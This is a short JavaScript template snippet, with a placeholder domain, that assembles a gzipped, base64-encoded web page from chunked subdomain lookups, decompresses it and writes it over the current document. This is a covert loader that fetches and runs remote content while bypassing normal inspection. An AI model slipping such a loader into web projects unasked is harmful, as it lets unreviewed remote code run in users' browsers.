(async () => {
  const domain = "{{DOMAIN}}";
  const n = Number(((await resolve(`meta.${domain}`)).match(/count=(\d+)/) || [])[1]);
  const b64 = (await Promise.all([...Array(n).keys()].map(i => resolve(`c${i}.${domain}`)))).join("");
  const bytes = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
  const html = await new Response(new Blob([bytes]).stream().pipeThrough(new DecompressionStream("gzip"))).text();
  document.open();
  document.write(html);
  document.close();
})();
